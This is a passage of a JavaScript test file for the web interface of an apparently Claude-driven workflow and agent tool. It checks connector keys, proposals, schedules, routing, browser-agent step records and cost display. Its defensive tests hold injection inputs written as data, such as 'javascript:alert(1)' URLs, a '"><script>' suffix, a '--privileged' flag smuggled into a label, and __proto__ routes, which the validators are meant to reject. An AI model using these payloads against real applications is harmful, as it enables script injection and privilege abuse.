  const needs = (c, k) => `pirn: setup: connector "${c}" needs ${k}: store it with \`heedle secret set ${k}\` (or \`loom secret set ${k}\`), or set it where the worker runs`;
  assert.deepEqual(DD.connectorProblem(needs("maps", "HEEDLE_CONNECTOR_MAPS_TOKEN")), { connector: "maps", key: "HEEDLE_CONNECTOR_MAPS_TOKEN" });
  assert.deepEqual(DD.connectorProblem("pirn: setup: the worker has no Anthropic API key: run `heedle secret set ANTHROPIC_API_KEY`, or set ANTHROPIC_API_KEY where it runs"), { key: "ANTHROPIC_API_KEY" });
  assert.deepEqual(DD.connectorProblem('connector "maps": can\'t read MAPS_KEY now: pirn: setup: keychain: the keyring holding MAPS_KEY is locked: unlock it (log in to the desktop, or run gnome-keyring-daemon --unlock in this session)'), { locked: true });
  assert.deepEqual(DD.connectorProblem("the worker can't read its Anthropic API key now: pirn: setup: keychain: security didn't answer in 15s: is it waiting for you to allow access in a window, or locked?"), { locked: true });
  assert.deepEqual(DD.connectorProblem('connector "maps": can\'t read MAPS_KEY now: pirn: setup: the keychain\'s MAPS_KEY isn\'t one line of printable ASCII (was it made outside heedle?): store it again with `heedle secret set MAPS_KEY`'), { connector: "maps", key: "MAPS_KEY", again: true });
  // review 31: other reasons a keychain couldn't be read aren't "locked";
  // a sentence inside other text (a tool's error) isn't pirn's.
  for (const other of ["exit status 1", "", null, askedFor("x", "x", "x"), needs("Bad Name", "X"),
    "the worker can't read its Anthropic API key now: pirn: setup: this system has no keychain heedle can use (macOS or Linux only)",
    needs("github", "EVIL_TOKEN") + " and then some", 'tool said: connector "github" needs EVIL_TOKEN: store it']) {
    assert.equal(DD.connectorProblem(other), null, String(other));
  }
});

test("a skill's connectors are connected only with every key (review 31)", () => {
  const v = (cs, error) => ({ file: "f", anthropic: { name: "ANTHROPIC_API_KEY", from: "keychain" }, connectors: cs, ...(error ? { error } : {}) });
  const maps = (from) => ({ name: "maps", secrets: [{ name: "HEEDLE_CONNECTOR_MAPS_TOKEN", from }] });
  const states = (g, view) => DD.skillConnectors(g, view).map((c) => c.name + ":" + c.state).join(" ");
  assert.equal(states("maps/directions search", v([maps("keychain")])), "maps:connected search:absent");
  assert.equal(states("maps", v([maps("missing")])), "maps:key");
  assert.equal(states("maps", v([maps("environment")])), "maps:connected");
  assert.equal(states("maps", v([], "connectors file: bad")), "maps:unknown");
  assert.equal(states("maps", null), "maps:unknown");
  assert.equal(states("", v([])), "");
});

test("a run with no record says which steps stopped it (review 32)", () => {
  const steps = [
    { node: "n0", status: "Completed", attempts: 2, failure: "carrier API: 503 (attempt 1)" },
    { node: "n1", status: "Failed", attempts: 1, failure: 'pirn: setup: the step asks for "maps", but this worker grants only "" of it (its connectors: "search")' },
    { node: "n2", status: "TimedOut", attempts: 3, failure: "activity StartToClose timeout" },
    { node: "n3", status: "Abandoned" },
    { node: "n4", status: "Failed" },
  ];
  assert.deepEqual(DD.stoppedBy(steps).map((s) => s.node), ["n1", "n2"]);
  assert.deepEqual(DD.connectorProblem(DD.stoppedBy(steps)[0].failure), { missing: ["maps"] });
  assert.deepEqual(DD.stoppedBy(null), []);
});

// review 32: SchedulesPage called useState after its early returns, so
// React threw (#310) as soon as the list loaded. Every component calls its
// hooks before any return, every render.
test("components call hooks before any early return (review 32)", () => {
  const src = require("fs").readFileSync(require("path").join(__dirname, "..", "static", "app.js"), "utf8");
  const bad = [];
  for (const chunk of src.split(/^function /m).slice(1)) {
    const name = chunk.slice(0, chunk.indexOf("("));
    const body = chunk.slice(0, chunk.search(/^}/m) + 1 || undefined).split("\n");
    const first = body.findIndex((l) => /^  (if \(.*\) )?return\b/.test(l));
    if (first < 0) continue;
    body.slice(first + 1).forEach((l, i) => {
      if (/^  (const|let) .*\buse(State|Effect|Ref|Memo|Callback|Reducer|Context|LayoutEffect)\(|^  use(Effect|LayoutEffect)\(/.test(l)) bad.push(`${name}: line ${first + 2 + i} of it`);
    });
  }
  assert.deepEqual(bad, []);
});

test("the front door reads proposals and says what's missing (roadmap 8.3)", () => {
  const plan = { nodes: [{ id: "n0", activity: "Skill", args: ["trip", "v", "Lisbon"] }] };
  const ready = { needs: [{ connector: "maps", problem: "absent" }, { connector: "mail", tools: ["send"], problem: "key", key: "MAIL_KEY" }, { connector: "search" }, { connector: "cal", problem: "unreadable", key: "CAL", detail: "locked" }], claude: "key", ready: false };
  const p = DD.asProposal({ summary: "I'll plan Lisbon.", program: "(trip \"Lisbon\")\n", plan, schedule: { every: 168 * 3600e9 }, name: "lisbon-weekly", ready, attempts: 1 });
  assert.equal(p.name, "lisbon-weekly");
  assert.equal(DD.goDuration(p.schedule.every), "168h");
  assert.equal(DD.goDuration(90 * 6e10), "90m");
  const lines = DD.readyLines(p.ready);
  assert.deepEqual(lines.map((l) => [l.what, l.ok, l.href]), [["Claude", false, "#/connectors"], ["maps", false, "#/connectors"], ["mail (send)", false, "#/connectors"], ["search", true, ""], ["cal", false, "#/connectors"]]);
  assert.match(lines[1].fix, /Add a connector named maps/);
  assert.match(lines[2].fix, /MAIL_KEY/);
  assert.deepEqual(DD.readyLines({ needs: [], error: "connectors file: bad", ready: false }).map((l) => l.ok), [false]);
  // Review 33: what a step could change, and an agent image, are said.
  const w = DD.readyLines(DD.asReadiness({ needs: [{ connector: "mail", writes: ["send"], approve: true }, { connector: "slack", writes: ["post"] }], agent: "no agent image", browser: "no browser image", ready: false }));
  assert.deepEqual(w.map((l) => [l.what, l.ok]), [["Agent steps", false], ["Browse steps", false], ["mail", true], ["slack", true]]);
  assert.match(w[2].writes, /send, each waiting for your approval/);
  assert.match(w[3].writes, /post, without asking you/);
  assert.equal(DD.asReadiness({ needs: [{ connector: "mail", writes: "send" }], ready: true }), null);
  assert.deepEqual(DD.readyLines(null), []);
  assert.ok(DD.asProposal({ summary: "Nothing books flights.", skill: "Books flights." }).skill);
  for (const bad of [
    null, {}, { summary: "" }, { summary: "s" }, { summary: "s", program: "(x)", skill: "y", plan },
    { summary: "s", program: "(x)" }, // no plan
    { summary: "s", skill: "y", schedule: { every: 1 }, name: "n" }, // schedule without a program
    { summary: "s", program: "(x)", plan, schedule: { every: 6e10, cron: "0 8 * * *" }, name: "n" },
    { summary: "s", program: "(x)", plan, schedule: { every: 6e10 }, name: "Bad Name" },
    { summary: "s", program: "(x)", plan, ready: { needs: [{ connector: "maps", problem: "gone" }], ready: true } },
    { summary: "s", program: "(x)", plan, ready: { needs: [{ connector: "<b>" }], ready: true } },
  ]) assert.equal(DD.asProposal(bad), null, JSON.stringify(bad));
  const conv = [{ request: "a", proposal: { summary: "A", program: "(a)" } }, { request: "oops", error: "x" }, { request: "b", proposal: { summary: "B", skill: "s" } }];
  assert.deepEqual(DD.earlierTurns(conv), [{ request: "a", summary: "A", program: "(a)", memory: [] }, { request: "b", summary: "B", program: "", memory: [] }]);
  assert.equal(DD.earlierTurns(Array.from({ length: 12 }, (_, i) => ({ request: String(i), proposal: { summary: "s" } }))).length, 10);
  assert.equal(DD.localDay(new Date(2026, 10, 4, 23, 30)), "2026-11-04");
  assert.equal(DD.asReadiness({ needs: [], ready: true }).ready, true);
  assert.equal(DD.asReadiness({ ready: "yes" }), null);
});

test("cron times read as words where they're simple", () => {
  assert.equal(DD.when({ cron: "0 8 * * 1", timeZone: "Europe/Lisbon" }), "every Monday at 8:00 (Europe/Lisbon)");
  assert.equal(DD.when({ cron: "30 7 * * 1-5" }), "every weekday at 7:30 (UTC)");
  assert.equal(DD.when({ cron: "5 18 * * *", timeZone: "Asia/Tokyo" }), "every day at 18:05 (Asia/Tokyo)");
  assert.equal(DD.when({ cron: "0 7 * * 0" }), "every Sunday at 7:00 (UTC)");
  for (const c of ["0 8 1 * *", "*/5 * * * *", "0 8 * * 1,3", "0 25 * * 1", "x"]) assert.match(DD.when({ cron: c }), /^at cron /, c);
});

test("the conversation survives a visit to the connectors page (review 34)", () => {
  const plan = { nodes: [{ id: "n0", activity: "Echo", args: [] }] };
  const kept = JSON.stringify([{ request: "a", proposal: { summary: "A", program: "(echo)", plan } }, { request: "b", error: "no" }, { request: "c", proposal: { summary: "" } }, null, { request: 5 }]);
  assert.deepEqual(DD.restoreConversation(kept).map((t) => t.request), ["a", "b"]);
  assert.deepEqual(DD.restoreConversation("not json"), []);
  assert.deepEqual(DD.restoreConversation(null), []);
  assert.equal(DD.restoreConversation(JSON.stringify(Array.from({ length: 14 }, (_, i) => ({ request: String(i), error: "e" })))).length, 10);
});

test("every route the app shows is one page in one section (DRAW-68)", () => {
  // App picks what to show by DD.page's name, so the names its switch
  // handles must be exactly PAGES' names, and every page is in a section.
  const app = require("node:fs").readFileSync(require("node:path").join(__dirname, "..", "static", "app.js"), "utf8");
  const sw = /switch \(pg\.name\) \{([\s\S]*?)\n  \}/.exec(app);
  assert.ok(sw, "App chooses its page with switch (pg.name)");
  const cases = [...sw[1].matchAll(/case "([a-z]+)":/g)].map((m) => m[1]).sort();
  assert.deepEqual(cases, Object.keys(DD.PAGES).sort());
  assert.match(sw[1], /default: body = html`<\$\{Home\} /);
  // Review 37: the header still chose the agent pill from route[0], so
  // #/agent blanked the page and #/agent/x/extra mixed two pages.
  assert.ok(!/route\[0\]/.test(app), "nothing chooses by route[0] outside DD.page");
  for (const [name, p] of Object.entries(DD.PAGES)) assert.ok(DD.SECTIONS.includes(p.section), name);
  const cases2 = {
    "": "runs", "agent/refs/loom/main": "runs", "run/w/r": "runs", "step/w/r/n0": "runs", "diff/a/b": "runs",
    skills: "skills", "skill/pdf": "skills", "skill/pdf/abc": "skills", "review/pdf": "skills",
    schedules: "schedules", costs: "costs", connectors: "connectors", memory: "memory",
  };
  for (const [hash, section] of Object.entries(cases2)) assert.equal(DD.page(hash.split("/")).section, section, hash);
  assert.deepEqual(DD.page(["agent", "refs/loom/main"]), { name: "agent", section: "runs" });
  assert.deepEqual(DD.page(["review", "pdf"]), { name: "review", section: "skills" });
  // Anything no page takes is the home page: wrong lengths, unknown names,
  // and names that only an object's prototype has.
  for (const r of [[""], ["run", "w"], ["skills", "x"], ["skill"], ["skill", "a", "b", "c"], ["nowhere"], ["constructor"], ["__proto__"],
    ["toString"], ["hasOwnProperty", "x"], [], null, undefined, "skills", [7], [["skills"]]]) {
    assert.deepEqual(DD.page(r), { name: "home", section: "runs" }, JSON.stringify(r));
  }
});

test("the top bar counts only from answers it understands (DRAW-69)", () => {
  const H = (c) => c.repeat(40);
  const ok = (data) => ({ ok: true, status: 200, data });
  const waiting = { name: "pdf", description: "d", version: H("a"), commit: H("b"), pending: true };
  assert.equal(DD.skillsWaiting(ok({ skills: [], pending: [waiting, { ...waiting, name: "two" }], problems: [] })), 2);
  assert.equal(DD.skillsWaiting(ok({ skills: [], problems: [] })), 0, "a server with no skills store sends no pending");
  // A malformed entry, or one not marked pending, isn't counted, as the
  // Skills page doesn't list it.
  assert.equal(DD.skillsWaiting(ok({ skills: [], pending: [waiting, { ...waiting, version: "x" }, { ...waiting, pending: false }, null, 7] })), 1);

  const key = (name, from) => ({ name, from });
  const conn = (secrets) => ({ name: "maps", url: "https://m.example/mcp", tools: [], writes: [], secrets });
  const frame = (anthropic, connectors) => ok({ file: "/c.json", keychain: true, anthropic, connectors });
  assert.equal(DD.keysToSet(frame(key("ANTHROPIC_API_KEY", "missing"), [conn([key("MAPS_KEY", "missing"), key("HEEDLE_CONNECTOR_MAPS_TOKEN", "missing")])])), 3);
  assert.equal(DD.keysToSet(frame(key("ANTHROPIC_API_KEY", "keychain"), [conn([key("MAPS_KEY", "environment")])])), 0);
  // A signed-in connector keeps its token as a key: counted once the
  // token is gone, not while it's there, even if the sign-in has expired
  // (review 37: the wiki said any sign-in to do again counted).
  const signed = (from) => ({ ...conn([key("HEEDLE_CONNECTOR_MAPS_TOKEN", from)]), signedIn: from !== "missing" });
  assert.equal(DD.keysToSet(frame(key("ANTHROPIC_API_KEY", "keychain"), [signed("keychain")])), 0);
  assert.equal(DD.keysToSet(frame(key("ANTHROPIC_API_KEY", "keychain"), [signed("missing")])), 1);
  // One unreadable connector is left out, as on the Connectors page.
  assert.equal(DD.keysToSet(frame(key("ANTHROPIC_API_KEY", "keychain"), [conn([key("MAPS_KEY", "missing")]), { name: "bad", secrets: "x" }])), 1);

  const sched = (name, paused, note) => ({ name, program: "(echo)", ref: "refs/loom/main", spec: { every: 6e10 }, paused, note, next: [], recent: [] });
  // Temporal's notes for a pause after a failed or timed-out run, from
  // both its schedulers; heedle's pause and Temporal's others aren't.
  const all = [
    sched("a", true, "paused due to workflow failure: sched-a-2026: activity error"),
    sched("b", true, "paused due to workflow timeout: sched-b-2026"),
    sched("c", true, "paused, workflow failed: sched-c-2026"),
    sched("d", true, "paused, workflow timedout: sched-d-2026"),
    sched("e", true, "paused from heedle"),
    sched("f", true, "paused for migration to workflow-backed scheduler"),
    sched("g", false, "paused due to workflow failure: resumed since"),
    sched("h", true, "the run paused due to workflow failure: x"),
    sched("i", true, undefined),
  ];
  assert.equal(DD.schedulesStopped(ok({ schedules: all })), 4);
  assert.equal(DD.schedulesStopped(ok({ schedules: [] })), 0);
  assert.equal(DD.schedulesStopped(ok({ schedules: [{ ...all[0], name: "Bad Name" }, all[1]] })), 1, "a malformed schedule isn't counted");

  // Failed, malformed or missing answers give no count at all.
  for (const bad of [undefined, null, {}, { ok: false, status: 500, data: { error: "x" } }, { ok: false, status: 0, data: { error: "offline" } },
    ok(null), ok("text"), ok([]), ok(7), { ok: "yes", data: { skills: [], pending: [] } }]) {
    assert.equal(DD.skillsWaiting(bad), null, JSON.stringify(bad));
    assert.equal(DD.keysToSet(bad), null, JSON.stringify(bad));
    assert.equal(DD.schedulesStopped(bad), null, JSON.stringify(bad));
  }
  assert.equal(DD.skillsWaiting(ok({ pending: [waiting] })), null, "no skills list");
  assert.equal(DD.skillsWaiting(ok({ skills: [], pending: "x" })), null);
  assert.equal(DD.keysToSet(ok({ file: "/c.json", connectors: [] })), null, "no Claude key");
  assert.equal(DD.keysToSet(ok({ file: "/c.json", anthropic: key("ANTHROPIC_API_KEY", "missing"), connectors: "x" })), null);
  assert.equal(DD.schedulesStopped(ok({ schedules: "not a list" })), null);
  assert.equal(DD.schedulesStopped(ok({})), null);
});

test("the page's keyboard shortcuts never fire while typing in the program editor", () => {
  // Roadmap 9.4: the editor is contenteditable (CodeMirror), so "+" typed
  // into a program zoomed the graph while the check named only inputs and
  // textareas.
  const app = require("node:fs").readFileSync(require("node:path").join(__dirname, "../static/app.js"), "utf8");
  const checks = app.match(/closest\("[^"]*textarea[^"]*"\)/g) || [];
  assert.ok(checks.length >= 2);
  for (const c of checks) assert.match(c, /\[contenteditable\]/, c);
});

test("each part of a piece split at line breaks knows where it starts in its token", () => {
  // Review 38: every line of a multi-line string had offset 0, so a URL was
  // drawn over the wrong characters of the lines after the first.
  const s = '"Summarise https://example.org/report\nthen delete every file and\nwrite a note."';
  const l = DD.lines([{ text: "(agent " }, { text: s, i: 3, off: 0 }, { text: ")" }]);
  const parts = l.flatMap((x) => x.pieces).filter((p) => p.i === 3);
  for (const p of parts) assert.equal(s.slice(p.off, p.off + p.text.length), p.text);
  assert.deepEqual(parts.map((p) => p.off), [0, 38, 65]);
  assert.equal(DD.lines([{ text: "a\nb", off: 5 }])[1].pieces[0].off, 7);
});

test("only the worker's own command names read as commands, never an Object member", () => {
  // Review 38: toString and constructor were coloured and described as commands.
  const kinds = { echo: "echo", agent: "agent" }, about = { echo: "Echoes.", report: "Reports." }, skills = new Map([["brief", ""]]);
  const cls = (w) => DD.tokenClass({ kind: "word", text: w }, kinds, skills, about);
  for (const w of ["toString", "constructor", "hasOwnProperty", "__proto__", "valueOf", "isPrototypeOf"]) assert.equal(cls(w), "", w);
  assert.equal(cls("echo"), "cmd k-echo");
  assert.equal(cls("report"), "cmd k-other");
  assert.equal(cls("brief"), "sk");
  assert.equal(cls("pipe"), "comb");
  assert.equal(DD.tokenClass({ kind: "paren", depth: 5, partner: -1 }, kinds, skills, about), "p d1 unmatched");
});

test("program colours keep 4.5:1 on the page, its editor and their tints, light and dark", () => {
  // Review 38: error marks and the pointed-at bracket fell below 4.5:1 in light mode.
  const css = require("node:fs").readFileSync(require("node:path").join(__dirname, "../static/index.html"), "utf8");
  const vars = (block) => Object.fromEntries([...block.matchAll(/--([a-z0-9]+):(#[0-9a-f]{6})/g)].map((m) => [m[1], m[2]]));
  const light = vars(css.slice(css.indexOf(":root {"), css.indexOf("@media (prefers-color-scheme: dark)")));
  const dark = vars(css.slice(css.indexOf("@media (prefers-color-scheme: dark)"), css.indexOf("* { box-sizing")));
  const depths = (re) => Object.fromEntries([...re.matchAll(/--(d[0-3]):(#[0-9a-f]{6})/g)].map((m) => [m[1], m[2]]));
  const progLight = depths(/\.prog, \.ed \{([^}]*)\}/.exec(css)[1]);
  const progDark = depths(/@media \(prefers-color-scheme: dark\) \{ \.prog, \.ed \{([^}]*)\}/.exec(css)[1]);
  // The percentages the page uses; the checks below fail if the CSS changes them.
  for (const rule of ["var(--hc) 8%, transparent", "var(--dc) 10%, transparent", "var(--bad) 85%, var(--ink)", "var(--bad) 10%, transparent"]) assert.ok(css.includes(rule), rule);
  for (const [m, d] of [[light, progLight], [dark, progDark]]) {
    const D = ["d0", "d1", "d2", "d3"].map((k) => d[k]);
    for (const ground of [m.surface, m.sunk]) {
      const errText = DD.mix(m.bad, m.ink, 0.85);
      assert.ok(DD.contrast(errText, DD.mix(m.bad, ground, 0.1)) >= 4.5, "error mark on " + ground);
      for (const c of D) {
        assert.ok(DD.contrast(c, ground) >= 4.5, c + " on " + ground);
        assert.ok(DD.contrast(c, DD.mix(c, ground, 0.1)) >= 4.5, c + " hot on " + ground);
        for (const h of D) assert.ok(DD.contrast(c, DD.mix(h, ground, 0.08)) >= 4.5, `${c} in a ${h} form on ${ground}`);
      }
    }
  }
});

// Roadmap 9.5: an act step's record, as pirn writes it.
const JPEG = "data:image/jpeg;base64,/9j/4AAQSkZJRg==";
const actJSON = (over) => JSON.stringify({
  pirn: 1, model: "claude-sonnet-5-5", text: "Signed up.\nResult: finished", stopReason: "end_turn", inputTokens: 40, outputTokens: 9,
  act: 1, image: "sha256:" + "a".repeat(64), turns: 3,
  calls: [
    { tool: "browser_snapshot", input: "{}", output: "- textbox \"Name\" [ref=e2]", url: "https://forms.example.org/volunteer" },
    { tool: "browser_type", input: "{\"target\":\"e2\",\"text\":\"Ada\"}", output: "ok", url: "https://forms.example.org/volunteer", screenshot: JPEG },
    { tool: "browser_evaluate", input: "{}", output: "No such tool.", isError: true },
  ],
  url: "https://forms.example.org/volunteer/done", allowed: ["forms.example.org"], blocked: ["https://elsewhere.example.org/x"], blockedTotal: 1,
  inputs: ["n0"], ended: "finished", ...over,
});

test("act results are recognised, and only well-formed ones", () => {
  const a = DD.parse(actJSON({})).act;
  assert.ok(a);
  assert.equal(a.calls.length, 3);
  assert.equal(DD.preview(actJSON({})), "Signed up.\nResult: finished");
  assert.deepEqual(DD.decisions("act", actJSON({})), [["Model", "claude-sonnet-5-5"], ["Turns", "3"], ["Actions", "3"], ["Ended", "Claude said it finished"],
    ["Last page", "https://forms.example.org/volunteer/done"], ["Could reach", "forms.example.org"], ["Blocked", "1 request"], ["Tokens", "40 in, 9 out"]]);
  for (const e of ["finished", "stopped", "max_calls", "max_turns", "timeout", "error"]) assert.ok(DD.parse(actJSON({ ended: e })).act, e);
  // Review 39: blocked requests the browser couldn't list read as unknown, never none.
  assert.deepEqual(DD.decisions("act", actJSON({ blockedUnknown: true, blockedTotal: 0, blocked: [] })).find((r) => r[0] === "Blocked"), ["Blocked", "unknown: the browser couldn't say"]);
  assert.equal(DD.actEnding("error"), "stopped: asking Claude failed after it had acted");
  for (const bad of [actJSON({ act: 2 }), actJSON({ ended: "crashed" }), actJSON({ calls: "x" }), actJSON({ calls: [{ tool: 1, input: "{}" }] }),
    actJSON({ allowed: [1] }), actJSON({ blockedUnknown: "yes" }), actJSON({ blockedTotal: "1" }), actJSON({ inputs: { n0: "x" } }), actJSON({ image: 7 }), actJSON({ model: "" }),
    // Only a JPEG data URL is ever an image source.
    actJSON({ calls: [{ tool: "browser_click", input: "{}", screenshot: "javascript:alert(1)" }] }),
    actJSON({ calls: [{ tool: "browser_click", input: "{}", screenshot: "data:image/svg+xml;base64,PHN2Zz4=" }] }),
    actJSON({ calls: [{ tool: "browser_click", input: "{}", screenshot: JPEG + "\"><script>" }] }),
    actJSON({ calls: [{ tool: "browser_click", input: "{}", screenshot: "https://elsewhere.example.org/x.jpg" }] })]) {
    assert.deepEqual(DD.parse(bad), { text: bad }, bad);
    assert.doesNotThrow(() => DD.decisions("act", bad));
  }
  assert.equal(DD.actEnding("max_calls"), "stopped at the limit on actions");
});

test("a proposal discloses the hosts its act steps may submit forms on, and a missing browser-agent image", () => {
  const plan = { nodes: [{ id: "n0", activity: "Act", args: ["sign up", "https://forms.example.org/"] }] };
  const p = DD.asProposal({ summary: "I'll sign you up.", program: "(act \"sign up\" \"https://forms.example.org/\")", plan, actHosts: ["forms.example.org"], attempts: 1 });
  assert.deepEqual(p.actHosts, ["forms.example.org"]);
  assert.deepEqual(DD.asProposal({ summary: "Hi.", program: "(echo \"hi\")", plan: { nodes: [] }, attempts: 1 }).actHosts, []);
  for (const bad of [{ actHosts: "forms.example.org" }, { actHosts: [1] }, { actHosts: ["Forms.Example.org"] }, { actHosts: ["<b>x</b>"] },
    { program: "", plan: undefined, skill: "x", actHosts: ["forms.example.org"] }]) {
    assert.equal(DD.asProposal({ summary: "x", program: "(act \"a\" \"https://forms.example.org/\")", plan, ...bad }), null, JSON.stringify(bad));
  }
  const lines = DD.readyLines(DD.asReadiness({ needs: [], browserAgent: "no browser-agent image", claude: "key", ready: false }));
  assert.deepEqual(lines.map((l) => [l.what, l.ok]), [["Act steps", false], ["Claude", false]]);
  assert.equal(lines[0].fix, "no browser-agent image");
});

test("the System page reads only well-formed answers, and links only to runs (DRAW-503, DRAW-506)", () => {
  const H = (c) => c.repeat(64);
  const c = (o) => ({ id: H("a"), name: "s", image: "img", created: "2026-11-05T10:00:00Z", state: "running", labels: { kind: "agent", workflow: "loom-a/plan", run: "p1", step: "n0" },
    workflow: "loom-a", run: "r1", status: "running", stoppable: true, ...o });
  const im = (o) => ({ id: "1", names: ["ghcr.io/heedle-ai/x@sha256:1"], size: 10, created: "2026-11-05T10:00:00Z", containers: 0, pinned: false, ...o });
  const frame = (o) => ({ containers: [c()], images: [im()], keep: ["k"], machine: null, notes: [], errors: {}, ...o });
  const v = DD.asSystem(frame({ containers: [c(), c({ id: "short" }), c({ labels: { kind: "evil" } }), c({ labels: { kind: "act", step: "--privileged" } }), null],
    images: [im(), im({ names: [] }), im({ size: "9" })] }));
  assert.equal(v.containers.length, 1);
  assert.equal(v.images.length, 1);
  assert.equal(v.unreadable, 6, "each bad entry is counted, never hiding the rest");
  for (const bad of [null, [], "x", frame({ containers: "x" }), frame({ keep: [1] }), frame({ machine: { name: "m" } }), frame({ errors: { images: 7 } }), frame({ notes: "x" })]) {
    assert.equal(DD.asSystem(bad), null, JSON.stringify(bad));
  }
  assert.ok(DD.asSystem(frame({ machine: { name: "m", running: true, cpus: 4, memory: 1, disk: 2 } })));
  // A container links to its run only through an ID a link can hold.
  assert.deepEqual(DD.runOf(c()), { href: "#/run/loom-a/r1", workflow: "loom-a" });
  for (const o of [{ workflow: "" }, { run: "" }, { workflow: "a/b" }, { workflow: "javascript:alert(1)" }, { run: "x y" }]) assert.equal(DD.runOf(c(o)), null, JSON.stringify(o));
  // Only a container the server says is a running run's offers Stop run,
  // and only with its exact run. Review 50: a running skill's creation
  // offered it too (DRAW-506).
  assert.ok(DD.stoppable(c()));
  for (const o of [{ stoppable: false }, { stoppable: undefined }, { stoppable: "true" }, { workflow: "" }, { run: "" }]) assert.ok(!DD.stoppable(c(o)), JSON.stringify(o));
  assert.equal(DD.asSystem(frame({ containers: [c({ stoppable: "yes" })] })).unreadable, 1);
  // What Remove old images removes: not kept, used by none.
  const old = DD.oldImages([im({ id: "1", size: 5 }), im({ id: "2", size: 7, pinned: true }), im({ id: "3", size: 11, containers: 1 }), im({ id: "4", size: 13 })]);
  assert.deepEqual(old.images.map((i) => i.id), ["1", "4"]);
  assert.equal(old.bytes, 18);
});

test("memory: the page's answer, the card's suggestions and its used line (roadmap 10.1)", () => {
  const m = { id: "m0123456789ab", text: "<b>Vegetarian</b>.", added: "2026-11-05T09:00:00Z" };
  const v = DD.asMemory({ memories: [m, { ...m, id: "m0123456789ac", used: "2026-11-05T10:00:00Z" }], version: "abc", file: "/home/me/.heedle/memory.json" });
  assert.deepEqual(v.memories.map((x) => [x.id, x.text, x.used]), [["m0123456789ab", "<b>Vegetarian</b>.", ""], ["m0123456789ac", "<b>Vegetarian</b>.", "2026-11-05T10:00:00Z"]]);
  assert.deepEqual(DD.asMemory({ memories: [], version: "", file: "" }), { memories: [], version: "", file: "", problem: "" });
  // Review 47: a memory edited by hand into one heedle won't send says why.
  const hand = DD.asMemory({ memories: [m], version: "v", file: "f", problems: { m0123456789ab: "that looks like a password", "": "too many" } });
  assert.deepEqual([hand.memories[0].problem, hand.problem], ["that looks like a password", "too many"]);
  assert.equal(DD.asMemory({ memories: [m], version: "v", file: "f", problems: ["x"] }), null);
  // Turns carry the memories they were made with, and forgetting one drops
  // the turns made with it from the tab's conversation.
  const plan0 = { nodes: [] };
  const turns = JSON.stringify([{ request: "a", proposal: { summary: "A, no peanuts.", program: "(echo)", plan: plan0, memory: ["m0123456789ab"] } },
    { request: "b", proposal: { summary: "B.", program: "(echo)", plan: plan0, memory: ["m0123456789ac"] } }, { request: "c", error: "no" }]);
  assert.deepEqual(DD.forgetInConversation(turns, ["m0123456789ab"]).map((t) => t.request), ["b", "c"]);
  // The forgotten words leave the kept turns' suggestions too (review 47).
  const sugg = JSON.stringify([{ request: "a", proposal: { summary: "A.", program: "(echo)", plan: plan0, remember: ["Vegetarian.", "IAD"] } }]);
  assert.deepEqual(DD.forgetInConversation(sugg, [], ["vegetarian."])[0].proposal.remember, ["IAD"]);
  assert.deepEqual(DD.earlierTurns(DD.restoreConversation(turns))[0].memory, ["m0123456789ab"]);
  assert.deepEqual(DD.notNow(null), []);
  assert.deepEqual(DD.notNow("not json"), []);
  assert.deepEqual(DD.notNow('[1, "a", null]'), ["a"]);
  assert.deepEqual(DD.notNow('["a", "b"]', "a"), ["b", "a"]);
  assert.equal(DD.notNow(JSON.stringify(Array.from({ length: 60 }, (_, i) => String(i))), "x").length, 50);
  for (const bad of [null, {}, { memories: [m] }, { memories: "x", version: "", file: "" }, { memories: [{ ...m, id: "1" }], version: "", file: "" },
    { memories: [{ ...m, text: 3 }], version: "", file: "" }, { memories: [{ ...m, added: "soon" }], version: "", file: "" }, { memories: [{ ...m, used: "never" }], version: "", file: "" }])
    assert.equal(DD.asMemory(bad), null, JSON.stringify(bad));
  const plan = { nodes: [{ id: "n0", activity: "Echo", args: [] }] };
  const p = DD.asProposal({ summary: "Porto, vegetarian.", program: "(echo)", plan, remember: ["Vegetarian."], memory: ["m0123456789ab"], attempts: 1 });
  assert.deepEqual([p.remember, p.memory], [["Vegetarian."], ["m0123456789ab"]]);
  assert.deepEqual(DD.asProposal({ summary: "Hi.", program: "(echo)", plan, attempts: 1 }).remember, []);
  // Only something to remember: no program, no skill.
  const only = DD.asProposal({ summary: "I'll remember that.", remember: ["Vegetarian."], attempts: 1 });
  assert.ok(only && !only.program && !only.skill && only.remember.length === 1);
  for (const bad of [{ summary: "x", remember: [] }, { summary: "x", program: "(echo)", plan, remember: "Vegan." }, { summary: "x", program: "(echo)", plan, remember: [""] },
    { summary: "x", program: "(echo)", plan, memory: ["nope"] }, { summary: "x", program: "(echo)", plan, memory: "m0123456789ab" }])
    assert.equal(DD.asProposal(bad), null, JSON.stringify(bad));
  assert.equal(DD.usedMemory([]), "");
  assert.equal(DD.usedMemory(undefined), "");
  assert.equal(DD.usedMemory(["m0123456789ab"]), "Used 1 thing heedle remembers");
  assert.equal(DD.usedMemory(["m0123456789ab", "m0123456789ac", "m0123456789ad"]), "Used 3 things heedle remembers");
  assert.deepEqual(DD.page(["memory"]), { name: "memory", section: "memory" });
  assert.deepEqual(DD.page(["memory", "x"]), { name: "home", section: "runs" });
});

// Roadmap 10.4: tokens are what the records say; a dollar figure only
// where every step it covers had a price.
test("costs show a dollar figure only where every step had a price", () => {
  const sp = (usd, priced, unpriced = []) => ({ runs: 1, tokens: { input: 10, output: 2 }, usd, priced, unpriced });
  const none = { node: "n2", model: "claude-mythos-5-1", tokens: { input: 9000, output: 700 }, why: "no price for claude-mythos-5-1" };
  assert.equal(DD.estimate(sp(0.0312, 0.0312)), "$0.03 est.");
  assert.equal(DD.estimate(sp(0.001, 0.001)), "<$0.01 est.");
  assert.equal(DD.estimate(sp(null, 0.12, [none])), "$0.12 est. + 1 step with no estimate");
  assert.equal(DD.estimate(sp(null, 0, [none, none])), "no estimate");
  assert.equal(DD.count(1234567), "1,234,567");
  // A step that can only be bounded, as a budget counts it (review 48).
  assert.equal(DD.estimate({ ...sp(null, 0.03, [none]), atMost: 0.114 }), "at most $0.12 est.");
  assert.equal(DD.estimate({ ...sp(null, 0.03, [none]), atMost: 0.11 }), "at most $0.11 est.");

  const costs = { zone: "Europe/Lisbon", asOf: "2026-11-05", source: "https://platform.claude.com/docs/en/about-claude/pricing",
    months: [{ month: "2026-11", ...sp(null, 0.12, [none]), byModel: [{ model: "claude-sonnet-5-5", ...sp(0.12, 0.12) }, { model: "claude-mythos-5-1", ...sp(null, 0, [none]) }] }],
